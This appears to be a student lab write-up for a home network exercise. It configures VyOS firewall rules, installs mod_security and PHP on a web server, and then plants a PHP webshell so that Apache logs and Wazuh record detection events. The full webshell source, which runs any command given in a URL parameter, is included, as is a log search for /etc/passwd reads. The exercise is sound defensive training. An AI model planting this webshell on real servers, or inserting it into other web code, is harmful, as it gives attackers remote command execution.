# Adding software to web01

## WAN-to-DMZ

on fw01:

 * allow established connections from DMZ to WAN

```
set firewall ipv4 name WAN-to-DMZ rule 1 description "Allow traffic back from DMZ to WAN"
set firewall ipv4 name WAN-to-DMZ rule 1 action accept
set firewall ipv4 name WAN-to-DMZ rule 1 state established
set firewall ipv4 name WAN-to-DMZ rule 1 state related
```

* temporary rule for software updates

```
set firewall ipv4 name DMZ-to-WAN rule 999 description "Temp rule for software updates"
set firewall ipv4 name DMZ-to-WAN rule 999 action accept
set firewall ipv4 name DMZ-to-WAN rule 999 source address 172.16.50.3
```

## mod_security

* ssh from mgmt01 -> web01

` sudo dnf install mod_security mod_security_crs php php-common php-opcache php-cli php-gd php-curl php-mysqlnd -y `

* on fw01, delete the rule 999

```
delete firewall ipv4 name DMZ-to-WAN rule 999
commit 
save
```

<img width="498" height="162" alt="image" src="https://github.com/user-attachments/assets/8c470b6f-4434-450f-a327-e68d9c0b4a53" />

* on web01, restart httpd and check that mod sec was installed

```
sudo systemctl restart httpd
sudo httpd -M | grep security2
```

<img width="957" height="71" alt="image" src="https://github.com/user-attachments/assets/bccf3cb5-bed0-4f5e-ba33-50ecab356597" />


* check connectivity between rw01 and web01

<img width="344" height="144" alt="image" src="https://github.com/user-attachments/assets/ddb9a569-7272-4b36-803a-53e83fe5a6e3" />


## PHP webshell

* put rule 999 back up
* via web01

```
sudo dnf update
sudo dnf install net-tools
sudo vi shell.php
```

in that file import:

```
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" autofocus id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd'] . ' 2>&1');
    }
?>
</pre>
</body>
</html>
```

`systemctl restart httpd`

* access on rw01 via 172.16.50.3/shell.php

* I was unable to get this to work but was given permission to skip

* check the apache logs on web01

`sudo cat /var/log/httpd/error_log | grep /etc/passwd`

<img width="1269" height="790" alt="image" src="https://github.com/user-attachments/assets/5d37e6ab-6b8c-497b-b85c-14fccb3091ad" />

* access Wazuh via mgmt01 at http://172.16.200.10 to find the events

<img width="1139" height="595" alt="image" src="https://github.com/user-attachments/assets/2f19b29b-9dc5-42ed-a8fd-5a16d8bc17ec" />




